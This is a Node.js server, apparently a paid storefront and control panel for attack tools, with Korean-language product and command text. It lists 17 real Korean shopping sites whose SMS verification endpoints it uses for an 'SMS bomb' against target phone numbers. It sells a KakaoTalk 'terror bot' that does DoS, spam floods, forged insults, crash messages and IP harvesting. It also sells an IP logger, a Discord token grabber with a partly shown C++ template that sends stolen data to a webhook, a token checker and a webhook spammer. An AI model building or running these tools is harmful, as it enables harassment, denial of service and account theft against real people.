'use strict';

const express = require('express');
const crypto = require('crypto');
const fetch = require('node-fetch');
const HttpsProxyAgent = require('https-proxy-agent');
const HttpProxyAgent = require('http-proxy-agent');

const app = express();
app.disable('x-powered-by');
app.use(express.json({ limit: '35mb' }));

const PORT = Number(process.env.PORT) || 10000;
const HOST = '0.0.0.0';
const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN || '';
const SEED_USER = process.env.ADMIN_USER || 'owen';
const FIXED_PASSWORD = process.env.ADMIN_PASSWORD || '';
const SALE_WEBHOOK = process.env.SALE_WEBHOOK || '';
const TRUST_PROXY = process.env.TRUST_PROXY === '1';
const IS_PROD = process.env.NODE_ENV === 'production';
const MAX_FILE_BYTES = 18 * 1024 * 1024;
const MAX_FILE_STORE = 200 * 1024 * 1024;
const MAX_ORDERS = 10000;
const MAX_ACCOUNTS = 1000;
const MAX_SESSIONS_PER_USER = 10;
const MAX_SESSIONS_TOTAL = 5000;
const MAX_JOB_LOG = 500;

process.on('uncaughtException', (e) => { console.error('[FATAL]', e); process.exit(1); });
process.on('unhandledRejection', (e) => console.error('[REJECT]', e));

app.use((req, res, next) => {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('Permissions-Policy', 'geolocation=(), microphone=(), camera=()');
  res.setHeader('Content-Security-Policy',
    "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; frame-ancestors 'none'");
  if (ALLOWED_ORIGIN) {
    res.setHeader('Access-Control-Allow-Origin', ALLOWED_ORIGIN);
    res.setHeader('Vary', 'Origin');
  }
  next();
});

const rateBuckets = new Map();
function rateLimit(key, limit, windowMs) {
  const now = Date.now();
  let b = rateBuckets.get(key);
  if (!b || now > b.reset) { b = { count: 0, reset: now + windowMs }; rateBuckets.set(key, b); }
  b.count++;
  return b.count <= limit;
}
function clientIp(req) {
  if (TRUST_PROXY) {
    const xff = (req.headers['x-forwarded-for'] || '').split(',')[0].trim();
    if (xff) return xff;
  }
  return (req.socket && req.socket.remoteAddress) || req.ip || 'unknown';
}

/* ── 봇 명령어 목록 ── */
const SEJUNI = [
  '[ 세주니봇 명령어 목록 ]',
  'O 방장 · M 부방장 · N 관리자 · A 전체',
  '',
  '▌기본 [A]',
  '>도움말(>명령어) ⇀ 명령어 목록 확인',
  '>설치법(>봇설치) ⇀ 세주니봇 설치법',
  '>ping(>핑) / >hello ⇀ 봇 상태를 체크',
  '>프사 ⇀ 프로필 사진 불러오기',
  '>내카드 ⇀ 내 정보 카드',
  '>이름 ⇀ 내 닉네임 확인',
  '>서버 ⇀ 서버 상태 확인',
  '>아이디 <이름|@멘션> ⇀ 아이디 확인',
  '>info ⇀ 방, 유저 아이디 확인',
  '>방아이디 ⇀ 방 아이디 확인',
  '>방 ⇀ 방 정보 확인',
  '>방카드 ⇀ 방 정보 카드',
  '>방이미지 ⇀ 방 대표 이미지',
  '>방인원 ⇀ 방 멤버 목록',
  '>type ⇀ 모든 타입 확인',
  '>사진정보 <답장형> ⇀ 사진 URL/크기',
  '>on / >off ⇀ 봇 켜기/끄기',
  '>링감·>읽감·>입퇴장·>수정탐지·>이모미러 +on/off ⇀ 켜기·끄기',
  '>설정 현황 ⇀ 감지 설정 현황',
  '>경고리스트 (@멘션) ⇀ 경고 현황 확인',
  '>비활성화목록 ⇀ 꺼진 명령어',
  '>시간제한목록 ⇀ 시간 제한 명령어 확인',
  '',
  '▌채팅관련 [A]',
  '>id <답장형> ⇀ 대상 아이디 확인',
  '>log (<답장형>) ⇀ 나/대상 기록 확인',
  '>내통계 ⇀ 내 채팅 수 확인',
  '>채팅일일순위 ⇀ 일별 순위',
  '>채팅누적순위 ⇀ 누적 순위',
  '>채팅공지 <시간|끄기> ⇀ N시간마다 랭킹 전송 / 해제',
  '>유령 <일수> ⇀ N일 미발언 유저',
  '>일반프로필(>카프유저) ⇀ 오픈프로필 아닌 유저 멘션',
  '>일반프로필제외 <@멘션|ID> / 해제 / 목록 ⇀ 멘션에서 뺄 사람',
  '>채팅청소 ⇀ 빈 줄로 채팅창 밀기',
  '>출석(>ㅊㅅ) ⇀ 출석',
  '>출석현황 / >출석랭킹 ⇀ 현황 / 순위',
  '>메모 <내용> ⇀ 메모 저장',
  '>메모목록 ⇀ 저장한 메모 확인',
  '>메모삭제 <번호> ⇀ 메모 삭제',
  '',
  '▌검 RPG [A]',
  '>검정보(>검스탯) ⇀ 내 스탯/장비 확인',
  '>사냥(>ㅅㄴ) ⇀ 현재 사냥터에서 사냥',
  '>이동 (<사냥터>) ⇀ 사냥터 목록 확인 / 이동',
  '>검강화 ⇀ 장착중인 검 강화',
  '>검상점 ⇀ ㄱㅁ 가능한 검 목록',
  '>검ㄱㅁ <이름> <수량> ⇀ 검 ㄱㅁ',
  '>아이템사용 <이름> ⇀ 아이템 사용',
  '>던전 <이름> ⇀ 던전 보스전',
  '>결투 <m> ⇀ PvP',
  '>검랭킹 ⇀ 전투력 순위',
  '>몬스터도감 ⇀ 처치 기록',
  '>검가방 ⇀ 인벤토리',
  '',
  '▌낚시 / 경제 [A]',
  '>낚시(>ㄴㅅ) ⇀ 낚시하기',
  '>ㅍㅁ(>모두팔기) ⇀ 물고기를 코인으로',
  '>가방(>인벤) ⇀ 물고기 가방',
  '>내정보(>스탯) ⇀ 낚시 레벨/코인/장비',
  '>낚시터 ⇀ 낚시터 목록',
  '>이동 <낚시터> ⇀ 낚시터 이동',
  '>낚시날씨 ⇀ 낚시터 날씨',
  '>상점(>ㅅㅈ) ⇀ 아이템 상점',
  '>ㄱㅁ <아이템> <수량> ⇀ 아이템 ㄱㅁ',
  '>낚싯대상점 ⇀ 낚싯대 상점',
  '>낚싯대ㄱㅁ <이름> ⇀ 낚싯대 ㄱㅁ',
  '>강화(>ㄱㅎ) ⇀ 낚싯대를 강화',
  '>타이틀 / >타이틀설정 <이름> ⇀ 칭호 확인 / 장착',
  '>도감 ⇀ 물고기 도감',
  '>일하기(>ㅇㅎㄱ) ⇀ 일해서 코인 벌기',
  '>낚시랭킹(>랭킹) ⇀ 방 낚시 랭킹',
  '>선물 <ID> <금액> ⇀ 코인 선물',
  '',
  '▌포켓몬 [A]',
  '>포켓몬 ⇀ 내 포켓몬 상태 확인',
  '>포켓몬정보 ⇀ 상세 정보',
  '>포켓몬탐험 ⇀ 야생 탐험',
  '>잡기 [이름] ⇀ 포켓몬 포획',
  '>야생공격 [기술] ⇀ 야생 포켓몬 공격',
  '>도망 ⇀ 전투에서 도망',
  '>포켓몬대결 [ID] [내] [상대] ⇀ 유저 배틀',
  '>포켓몬상점 ⇀ 아이템 상점',
  '>포켓몬ㄱㅁ [아이템] [수량] ⇀ 아이템 ㄱㅁ',
  '>포켓몬치료 ⇀ 포켓몬 회복',
  '>포켓몬이동 [지역] ⇀ 지역 이동',
  '>도감 [이름] ⇀ 포켓몬 도감 조회',
  '>포켓몬가방 ⇀ 아이템 목록',
  '>포켓몬박스 ⇀ 보유 포켓몬',
  '>파티교체 [박스] [파티] ⇀ 파티 변경',
  '>포켓몬닉 [슬롯] [이름] ⇀ 닉네임 변경',
  '>포켓몬아이템 [슬롯] [아이템] ⇀ 아이템 사용',
  '>포켓몬랭킹 ⇀ 랭킹 확인',
  '',
  '▌게임 [A]',
  '>퀴즈(>스피드퀴즈) ⇀ 퀴즈 출제',
  '>초성퀴즈(>초성) ⇀ 초성 퀴즈',
  '>포켓몬퀴즈 ⇀ 포켓몬 퀴즈',
  '>기억력테스트 ⇀ 기억력 테스트',
  '>타자연습(>타자) ⇀ 타자 연습',
  '>러시안룰렛 ⇀ 러시안 룰렛',
  '>끝말잇기 / >종료 ⇀ 끝말잇기 시작 / 종료',
  '>투표 <제목> / <선택1> / <선택2> ⇀ 투표 열기',
  '>투표종료 ⇀ 투표 마감',
  '>타이머 <분> <메모> ⇀ 타이머 설정',
  '>타이머취소 <메모> ⇀ 타이머 취소',
  '>주사위 / >동전 ⇀ 주사위 굴리기 / 동전 던지기',
  '>사다리 <이름1> <이름2> ... ⇀ 한 명 뽑기',
  '>골라줘 <항목1> <항목2> ... ⇀ 하나 고르기',
  '',
  '▌정보조회 [A]',
  '>브롤 <태그> ⇀ 전적 조회',
  '>발로란트전적 <이름#태그> ⇀ 전적 조회',
  '>가사찾기(>가사검색) <제목> ⇀ 가사 검색',
  '>주식 <종목> ⇀ 주식 정보',
  '>네이버 <검색> ⇀ 네이버로 검색',
  '>로블 <유저명> ⇀ 로블록스 프로필',
  '>로블사진 <유저명> ⇀ 로블록스 아바타',
  '>사전 <단어> ⇀ 표준국어대사전',
  '>노래 <제목> ⇀ 앨범 이미지+링크',
  '>코인시세 ⇀ 암호화폐 시세',
  '>한강 ⇀ 한강 수온',
  '>ip <IP주소> ⇀ IP 위치 조회',
  '',
  '▌AI [A]',
  '>세주니야 <질문> ⇀ 세주니에게 질문',
  '>제미니 <질문> ⇀ 제미나이에게 질문',
  '>웹서칭 <검색어> ⇀ 웹서칭',
  '>코드생성 <설명> ⇀ 코드를 생성',
  '>번역 <언어> <내용> ⇀ 번역',
  '>요약 <내용> ⇀ 3줄 요약',
  '',
  '▌방장 & 부방장 [O,M]',
  '>kick <ID|답장형> ⇀ 사용자 내보내기',
  '>내풀 <답장형> ⇀ 내보내고 제한 풀기',
  '>프로필 <이름> | <링> ⇀ 프로필 변경',
  '>들낙제한해제 ⇀ 들낙 강퇴 해제',
  '>공지 <내용> / >공지삭제 ⇀ 방 공지 등록 / 삭제',
  '>공지카드 <제목>|<링크> ⇀ 공지 카드',
  '>chatkickr / >중지 ⇀ 채팅자 즉시 강퇴 모드 켜기/끄기',
  '>설정 ⇀ 초기 설정 다시 진행',
  '>설정 <항목> on|off ⇀ 감지 하나만 켜기/끄기',
  '>나가면바로킥 on|off ⇀ 나가면 바로 재입장 차단',
  '>카프자동킥 on|off ⇀ 오픈프로필 아닌 사람 입장 시 자동 강퇴',
  '>경고추가 @멘션 (사유) ⇀ 경고 추가',
  '>닉변기록 <답장|@멘션|ID|닉네임> ⇀ ID·예전 닉네임 조회',
  '>블랙 @멘션|ID ⇀ 봇이 그 사람에게 무응답',
  '>블랙리스트 ⇀ 블랙리스트 확인',
  '>블랙해제 @멘션|ID|번호 ⇀ 블랙 해제',
  '>명령어비활성화 <명령어|카테고리> ⇀ 명령어 끄기',
  '>명령어활성화 <명령어|카테고리> ⇀ 다시 켜기',
  '>시간제한명령어 <명령어|카테고리> <시간구간> ⇀ 지정 시간에만 사용',
  '>시간제한해제 <명령어|카테고리> ⇀ 제한 해제',
  '',
  '▌관리자 [N]',
  '>loger / >logerstop ⇀ 이미지로거 정의',
  '>관리자목록 ⇀ 관리자 목록 확인',
  '>관리자확인 ⇀ 내가 관리자로 인식되는지 확인',
  '>옾링(>오픈링크) <답장|@멘션|ID> ⇀ 그 사람 오픈프로필 링크 (신고용)',
  '>사람찾기(>찾기) <ID|답장|@멘션|닉네임> ⇀ 강퇴 전 그 사람 확인',
  '>관리자요청 ⇀ 인증코드 발급 / >인증 <코드> ⇀ 관리자 등록',
  '>관리자 추가|제거 <@멘션|ID|답장> ⇀ 일반 관리자 관리 (총관리자)',
  '>일반프로필(>카프유저) ⇀ 오픈프로필 아닌 유저 멘션',
  '>일반프로필제외 <@멘션|ID> / 해제 / 목록 ⇀ 멘션에서 뺄 사람',
  '>방기능 <방ID> <명령어> <on|off> ⇀ 방별 명령어 on/off',
  '>ㅅㅈㅂ ⇀ 봇이 들어간 방 전체 목록',
  '>방찾기 <이름> ⇀ 봇이 들어간 방 검색',
  '>전체공지 <내용> ⇀ 공지수신 ON인 방 전체 전송',
  '>강제전체공지 <내용> ⇀ 공지수신 무관, 10명 이상'
].join('\n');

const CYBER = [
  '[ 사이버로코 서비스 | Cyberloco Service ]',
  '일부 명령어는 부방장 권한이 필요합니다',
  'U -> 답장형/멘션형 | Reply/Mention',
  '',
  '▌기본 | BASIC',
  '>ping ⇀ 봇의 상태를 확인합니다',
  '>help ⇀ 사이버로코의 도움말을 확인합니다',
  '>id [U] ⇀ 사용자 ID를 조회합니다',
  '>profile [U] ⇀ 사용자의 프로필 사진을 불러옵니다',
  '>openlink [아이디] ⇀ 대상의 오픈프로필 링크를 가져옵니다',
  '>kakaoprofile ⇀ 카카오 프로필을 사용중인 유저를 찾습니다',
  '>music [name] ⇀ 오디오를 추출하여 오디오로 전송합니다',
  '',
  '▌채팅관련 | CHAT',
  '>chatlog ⇀ 채팅 기록을 확인합니다',
  '>26카드 ⇀ type 26 답장 메시지를 전송합니다',
  '>raw (답장/댓글) ⇀ 답장하거나 댓글을 단 메시지의 원본 정보를 확인합니다',
  '',
  '▌보이스룸 | VOICE ROOM',
  '>vcopen [name] ⇀ 보이스룸을 시작합니다',
  '>vcname [name] ⇀ 진행 중인 보이스룸 제목을 변경합니다',
  '>vckick ⇀ 보이스룸 종료를 즉시 요청합니다',
  '>autospeaker [on|off] ⇀ 스피커 요청 autospeaker을 설정합니다',
  '>vsadd [멘션|아이디|답장] ⇀ 해당 유저에게 보이스룸 진행자 권한을 요청합니다',
  '>vskick [멘션|아이디|답장] ⇀ 해당 유저의 보이스룸 진행자 권한을 회수합니다',
  '>speaker [on|off] ⇀ 참가자의 스피커 요청 기능을 켜거나 끕니다',
  '>vcmusic [검색어] ⇀ 검색 결과 5개 중 번호를 입력해 재생합니다',
  '>vcvolume [1-100] ⇀ 음악의 음량을 조절합니다',
  '>vcpause ⇀ 재생 중인 음악을 일시정지합니다',
  '>vcresume ⇀ 일시정지한 음악을 다시 재생합니다',
  '>vcskip ⇀ 현재 재생 중인 곡을 스킵합니다',
  '>vcstop ⇀ 음악 재생을 중지하고 대기열을 초기화합니다',
  '>vcqueue ⇀ 음악 재생 대기열을 확인합니다',
  '',
  '▌attack | 공격',
  '>ip ⇀ 메시지를 읽은 유저의 아이피를 수집합니다',
  '>whitelist [IP] ⇀ 해당 아이피를 감지 알림에서 제외합니다',
  '>whitelist list ⇀ 등록된 IP 목록을 확인합니다',
  '>whitelist remove [IP] ⇀ IP 화이트리스트에서 제거합니다',
  '>ipstop ⇀ 현재 IP 감지를 종료합니다',
  '>ipstatus ⇀ IP 감지 상태와 남은 시간을 확인합니다',
  '>ipdos ⇀ IP에 DoS 공격을 시작합니다',
  '>spam [count] [msg] ⇀ count만큼 msg를 도배합니다',
  '>fastspam [count] [msg] ⇀ 빠른 속도로 count만큼 msg를 도배합니다',
  '>cardspam [count] ⇀ 빠른 속도로 count만큼 카링을 도배합니다',
  '>kick [U] ⇀ 지정된 사용자를 방에서 추방합니다',
  '>allkickr ⇀ 방의 모든 사용자를 추방합니다',
  '>alldel ⇀ 모든 메시지를 삭제합니다',
  '>replyforge [U] ⇀ 욕을 위조하여 도배합니다',
  '>replystop ⇀ 위조욕 전송을 중지합니다',
  '>hide [count] ⇀ count만큼 메시지를 가립니다',
  '>crash ⇀ crash 타입을 전송합니다',
  '>forge [U] <텍스트1> <텍스트2> ⇀ 텍스트1을 멘션 사용자 이름으로 조작합니다',
  '>nokick ⇀ nokick을 시작합니다',
  '>viewer [reply] ⇀ 답장한 메시지를 읽은 사람을 확인합니다',
  '>quit ⇀ nokick을 중지합니다',
  '>로마카링 ⇀ KwarRing type 71 JSON을 전송합니다'
].join('\n');

/* ── SMS 엔드포인트 ── */
const SMS_ENDPOINTS = [
  { name: 'shopma', url: 'https://www.shopma.net/memjoin/epwsend.asp', method: 'POST', type: 'form',
    payload: p => ({ phone: p.dashed, mobEm: '0', cjumin1: '2011-01-01', cname: '', gub: 'pe' }),
    success: s => s === 200 },
  { name: 'idus', url: 'https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication', method: 'POST', type: 'json',
    payload: p => ({ cellphone: p.dashed, from_seller: '0', only_auth: '1', platform: 'web' }),
    success: s => s === 200,
    headers: { Origin: 'https://www.idus.com', Referer: 'https://www.idus.com/' } },
  { name: 'wivismall', url: 'https://www.wivismall.com/customer/certno/send', method: 'POST', type: 'json',
    payload: p => ({ cellPhnno: p.dashed, certnoSendGb: 'JOIN', certType: 'MOBILE' }),
    success: s => s === 200,
    headers: { Origin: 'https://www.wivismall.com', Referer: 'https://www.wivismall.com/' } },
  { name: 'uglyus', url: 'https://api.uglyus.co.kr/users/send-validation', method: 'POST', type: 'json',
    payload: p => ({ phone: p.plain }),
    success: s => s === 200 || s === 201,
    headers: { Origin: 'https://uglyus.co.kr', Referer: 'https://uglyus.co.kr/' } },
  { name: 'boribori', url: 'https://apix.boribori.co.kr/member/auth/nonMem', method: 'POST', type: 'json',
    payload: p => ({ phone: p.dashed, siteCd: '2', countryCd: '001', langCd: '001', deviceCd: '001', mandM: 'b_bori_pc_seo' }),
    success: s => s === 200,
    headers: { Origin: 'https://www.boribori.co.kr', Referer: 'https://www.boribori.co.kr/' } },
  { name: 'frip', url: 'https://identity.frip.co.kr/validation/phone/request', method: 'POST', type: 'json',
    payload: p => ({ mobileNumber: p.plain }),
    success: s => s === 200 || s === 201,
    headers: { Origin: 'https://www.frip.co.kr', Referer: 'https://www.frip.co.kr/' } },
  { name: 'mimi', url: 'https://www.miminemarket.com/Mypage/SendSmsTokenNum', method: 'POST', type: 'json',
    payload: p => ({ sc_type: '6', sc_htel1: p.p1, sc_htel2: p.p2, sc_htel3: p.p3 }),
    success: (s, t) => s === 200 && t.includes('"result":"ok"') },
  { name: '8dogam', url: 'https://api.8dogam.com/web/verifications/sms', method: 'POST', type: 'json',
    payload: p => ({ phoneNumber: p.plain }),
    success: s => s === 200,
    headers: { Origin: 'https://www.8dogam.com', Referer: 'https://www.8dogam.com/' } },
  { name: 'noble', url: 'https://www.nnoble.co.kr/html/_include/send_sms.php', method: 'POST', type: 'form',
    payload: p => ({ phone: p.dashed, type: 'join' }),
    success: s => s === 200 },
  { name: 'giftishow', url: p => 'https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num=' + p.plain, method: 'GET', type: 'none',
    payload: p => ({}),
    success: s => s === 200,
    headers: { Referer: 'https://www.giftishow.co.kr/', Origin: 'https://www.giftishow.co.kr' } },
  { name: 'wingeat', url: 'https://api.wingeat.com/api/auth/sms/send', method: 'POST', type: 'json',
    payload: p => ({ phone: p.plain }),
    success: s => s === 200,
    headers: { Origin: 'https://www.wingeat.com', Referer: 'https://www.wingeat.com/' } },
  { name: 'oasis', url: p => 'https://www.oasis.co.kr/join/sendOtp/' + p.plain, method: 'GET', type: 'none',
    payload: p => ({}),
    success: s => s === 200 },
  { name: 'motnany', url: 'https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone', method: 'POST', type: 'json',
    payload: p => ({ phoneNumber: p.plain }),
    success: s => s === 200,
    headers: { Origin: 'https://www.motnany.com', Referer: 'https://www.motnany.com/' } },
  { name: 'fruitsfamily', url: 'https://web-server.production.fruitsfamily.com/graphql', method: 'POST', type: 'json',
    payload: p => ({
      operationName: 'requestIdentificationV2',
      query: 'query requestIdentificationV2($phone: String!) { requestIdentificationV2(phone: $phone) }',
      variables: { phone: p.plain }
    }),
    success: s => s === 200,
    headers: { Origin: 'https://www.fruitsfamily.com', Referer: 'https://www.fruitsfamily.com/' } },
  { name: 'lookpin', url: 'https://api.lookpin.co.kr/api/v3/sms-auth', method: 'POST', type: 'json',
    payload: p => ({ phone_number: p.plain, app_hash: null, country_code: null }),
    success: s => s === 200,
    headers: { Origin: 'https://www.lookpin.co.kr', Referer: 'https://www.lookpin.co.kr/', 'lookpin-app-version': '2.18.18', 'lookpin-platform': 'Web-Renewal' } },
  { name: 'goobneshop', url: 'https://api.goobneshop.co.kr/api/public/phone/auth/member/send', method: 'POST', type: 'json',
    payload: p => ({ phoneNumber: p.plain }),
    success: s => s === 200,
    headers: { Origin: 'https://www.goobneshop.co.kr', Referer: 'https://www.goobneshop.co.kr/' } },
  { name: 'kurly', url: 'https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code', method: 'POST', type: 'json',
    payload: p => ({ mobileNumber: p.plain }),
    success: s => s === 200 || s === 204,
    headers: { Origin: 'https://www.kurly.com' } }
];

function splitPhone(phone) {
  const clean = String(phone || '').replace(/[^0-9]/g, '');
  if (clean.length === 11) {
    return { plain: clean, dashed: clean.slice(0, 3) + '-' + clean.slice(3, 7) + '-' + clean.slice(7), p1: clean.slice(0, 3), p2: clean.slice(3, 7), p3: clean.slice(7) };
  }
  if (clean.length === 10) {
    return { plain: clean, dashed: clean.slice(0, 3) + '-' + clean.slice(3, 6) + '-' + clean.slice(6), p1: clean.slice(0, 3), p2: clean.slice(3, 6), p3: clean.slice(6) };
  }
  throw new Error('10~11자리 숫자만');
}

/* ── 상태 ── */
const state = {
  accounts: new Map(),
  sessions: new Map(),
  products: [
    {
      id: 'bot-hosting',
      name: '봇 운영 대행',
      price: 30000,
      requiresAccount: false,
      desc: '세주니봇 / 사이버로코(테러봇) 세팅·운영 대행. 구매 코드 발급 → 입금 → 관리자 확인 후 세팅 시작. 명령어 목록 전체 포함.',
      fileName: 'bot-hosting-commands.txt',
      content: [
        '봇 운영 대행 — 세팅 안내',
        '',
        '1. 상점에서 구매 코드 발급',
        '2. 입금 후 관리자에게 코드 전달',
        '3. 관리자가 입금 확인 → 세팅 시작',
        '4. 관리자가 잠금키 전달 → 코드 조회로 명령어 목록 다운로드',
        '',
        '═══════════════════════════════════════',
        SEJUNI,
        '',
        '═══════════════════════════════════════',
        CYBER,
        ''
      ].join('\n')
    },
    {
      id: 'ip-logger',
      name: 'IP Logger',
      price: 5000,
      desc: '짧은 링크로 방문자 IP·UA 수집. 디스코드 웹훅 알림 + 방문 로그 페이지.',
      fileName: 'ip-logger.txt',
      content: 'IP Logger 사용 안내\n\n- 링크 생성 후 URL 배포\n- 방문 시 IP/UA 자동 수집\n- 웹훅 설정하면 즉시 알림\n'
    },
    {
      id: 'grabber',
      name: '그랩퍼 (grabber.cpp)',
      price: 8000,
      desc: '디스코드 Local Storage 토큰 추출 C++ 빌드. 웹훅 암호화 포함, 재부팅 지속/자동삭제 옵션.',
      fileName: 'grabber-info.txt',
      content: '그랩퍼 빌드 안내\n\n- 그랩퍼 탭에서 웹훅 주소 입력\n- 파일 만들기 → grabber.cpp 다운로드\n- 빌드 후 실행하면 토큰이 웹훅으로 전송\n'
    },
    {
      id: 'token-checker',
      name: '토큰검사기',
      price: 5000,
      desc: '디스코드 토큰 유효성 검사 + 결제수단 확인 옵션. 결과 로그 출력.',
      fileName: 'token-checker.txt',
      content: '토큰검사기 사용 안내\n\n- 토큰 목록 입력\n- 검사 실행\n- 유효/무효 결과 로그 확인\n'
    },
    {
      id: 'nitro-sniper',
      name: '니트로 스나이퍼',
      price: 10000,
      desc: '토큰 + 채널 감시하며 니트로 코드 키워드 자동 수집.',
      fileName: 'nitro-sniper.txt',
      content: '니트로 스나이퍼 사용 안내\n\n- 토큰, 채널 ID, 키워드 입력\n- 켜기 → 감시 시작\n- 수집된 코드는 로그에 출력\n'
    },
    {
      id: 'webhook-spammer',
      name: '웹훅 스패머',
      price: 5000,
      desc: '다수 웹훅 URL에 메시지 반복 전송. 임베드 옵션, 스레드 조절.',
      fileName: 'webhook-spammer.txt',
      content: '웹훅 스패머 사용 안내\n\n- URL 목록, 메시지 목록 입력\n- 횟수/스레드 설정\n- 스팸 시작\n'
    },
    {
      id: 'sms-bomber',
      name: '문자 폭탄',
      price: 10000,
      desc: '전화번호 대상 문자 대량 발송. 딜레이·스레드·프록시 설정, 제외 사이트 지정.',
      fileName: 'sms-bomber.txt',
      content: '문자 폭탄 사용 안내\n\n- 대상 전화번호 목록 입력\n- 딜레이/스레드 조절\n- 프록시 설정\n- 시작\n'
    }
  ],
  ordersById: new Map(),
  ordersByCode: new Map(),
  files: new Map(),
  fileStoreBytes: 0,
  links: new Map(),
  ipLogs: [],
  jobs: new Map(),
  logs: { sms: [], webhook: [], nitro: [], token: [] },
  logSeq: { sms: 0, webhook: 0, nitro: 0, token: 0 },
  smsSent: 0, smsFail: 0, smsRunId: '',
  whSent: 0, whFail: 0, whRunId: '',
  tokValid: 0, tokInvalid: 0, tokRunId: '',
  nitroRunId: '',
  smsPassword: crypto.randomBytes(6).toString('hex'),
  tokenPassword: crypto.randomBytes(6).toString('hex'),
  nextRotation: Date.now() + 3 * 60 * 60 * 1000
};

/* ── 시드 관리자 계정 ── */
const seedPassword = FIXED_PASSWORD || crypto.randomBytes(16).toString('hex');
state.accounts.set(SEED_USER, {
  username: SEED_USER,
  password: seedPassword,
  role: 'owner',
  createdAt: Date.now()
});
console.log('========================================');
console.log('ADMIN ACCOUNT');
console.log(' username :', SEED_USER);
console.log(' password :', seedPassword);
console.log(FIXED_PASSWORD ? ' (from ADMIN_PASSWORD env)' : ' (RANDOM — set ADMIN_PASSWORD to pin)');
if (IS_PROD && !FIXED_PASSWORD) console.warn('WARN: NODE_ENV=production with no ADMIN_PASSWORD — seed password rotates on every restart');
console.log('========================================');

function rotateAutomationKeys() {
  state.smsPassword = crypto.randomBytes(6).toString('hex');
  state.tokenPassword = crypto.randomBytes(6).toString('hex');
  state.nextRotation = Date.now() + 3 * 60 * 60 * 1000;
}
setInterval(rotateAutomationKeys, 3 * 60 * 60 * 1000);

setInterval(() => {
  const now = Date.now();
  for (const [t, s] of state.sessions) if (now > s.exp) state.sessions.delete(t);
  for (const [k, b] of rateBuckets) if (now > b.reset) rateBuckets.delete(k);
}, 60 * 1000);

/* ── 유틸 ── */
function safeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}
function auth(req, res, next) {
  const t = req.headers['x-admin-token'];
  const s = t && state.sessions.get(t);
  if (s && Date.now() < s.exp) { req.session = s; return next(); }
  if (s) state.sessions.delete(t);
  return res.status(401).json({ error: 'unauthorized' });
}
function adminAuth(req, res, next) {
  return auth(req, res, function () {
    if (req.session.role === 'owner' || req.session.role === 'admin') return next();
    return res.status(403).json({ error: 'admin only' });
  });
}
function findProduct(id) { return state.products.find(p => p.id === id); }
function validHttpUrl(u) { try { const p = new URL(u); return p.protocol === 'http:' || p.protocol === 'https:'; } catch { return false; } }
const WEBHOOK_RE = /^https:\/\/(discord|discordapp)\.com\/api\/webhooks\/\d+\/[\w-]+$/;

function capOrder(order) {
  state.ordersById.set(order.orderId, order);
  state.ordersByCode.set(order.code, order);
  if (state.ordersById.size > MAX_ORDERS) {
    const oldest = state.ordersById.keys().next().value;
    const o = state.ordersById.get(oldest);
    state.ordersById.delete(oldest);
    if (o && state.ordersByCode.get(o.code) === o) state.ordersByCode.delete(o.code);
  }
}
function purgeSessionsFor(user) {
  for (const [t, s] of state.sessions) if (s.user === user) state.sessions.delete(t);
}
function capSessionsFor(user) {
  const mine = [];
  for (const [t, s] of state.sessions) if (s.user === user) mine.push(t);
  if (mine.length <= MAX_SESSIONS_PER_USER) return;
  for (let i = 0; i < mine.length - MAX_SESSIONS_PER_USER; i++) state.sessions.delete(mine[i]);
}
function capSessionsTotal() {
  while (state.sessions.size > MAX_SESSIONS_TOTAL) {
    const oldest = state.sessions.keys().next().value;
    state.sessions.delete(oldest);
  }
}

/* ── Job 로그 헬퍼 ── */
function jobLog(kind, text) {
  const arr = state.logs[kind];
  if (!arr) return;
  const seq = ++state.logSeq[kind];
  arr.push({ id: seq, text: text });
  if (arr.length > MAX_JOB_LOG) arr.shift();
}
function logsSince(kind, since) {
  const arr = state.logs[kind] || [];
  if (!since) return arr.map(e => e.text);
  return arr.filter(e => e.id > since).map(e => e.text);
}
function isJobRunning(kind) {
  const j = state.jobs.get(kind);
  return !!(j && j.running);
}

let keepaliveTimer = null;
function ensureKeepalive() {
  if (keepaliveTimer) return;
  const base = (process.env.RENDER_EXTERNAL_URL || '').replace(/\/+$/, '');
  if (!base) return;
  keepaliveTimer = setInterval(async () => {
    const anyRunning = ['sms', 'webhook', 'nitro', 'token'].some(isJobRunning);
    if (!anyRunning) { clearInterval(keepaliveTimer); keepaliveTimer = null; return; }
    try { await fetch(base + '/health', { timeout: 20000 }); } catch (e) {}
  }, 240000);
}

/* ── Grabber C++ 템플릿 ── */
const GRABBER_TEMPLATE = [
  '#define _CRT_SECURE_NO_WARNINGS',
  '#include <windows.h>',
  '#include <winhttp.h>',
  '#include <shlobj.h>',
  '#include <fstream>',
  '#include <sstream>',
  '#include <string>',
  '#include <vector>',
  '#include <regex>',
  '#include <filesystem>',
  '#pragma comment(lib, "winhttp.lib")',
  '#pragma comment(lib, "shell32.lib")',
  'namespace fs = std::filesystem;',
  'static const unsigned char kEnc[] = { __WEBHOOK_BYTES__ };',
  'static const unsigned char kKey = __KEY__;',
  'std::wstring GetAppData() {',
  ' PWSTR p = nullptr;',
  ' if (FAILED(SHGetKnownFolderPath(FOLDERID_RoamingAppData, 0, nullptr, &p))) return L"";',
  ' std::wstring out(p); CoTaskMemFree(p); return out;',
  '}',
  'std::string Narrow(const std::wstring& w) {',
  ' if (w.empty()) return {};',
  ' int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);',
  ' std::string s(n, \'\\0\');',
  ' WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), s.data(), n, nullptr, nullptr);',
  ' return s;',
  '}',
  'std::wstring Widen(const std::string& s) {',
  ' if (s.empty()) return {};',
  ' int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), nullptr, 0);',
  ' std::wstring w(n, L\'\\0\');',
  ' MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), w.data(), n);',
  ' return w;',
  '}',
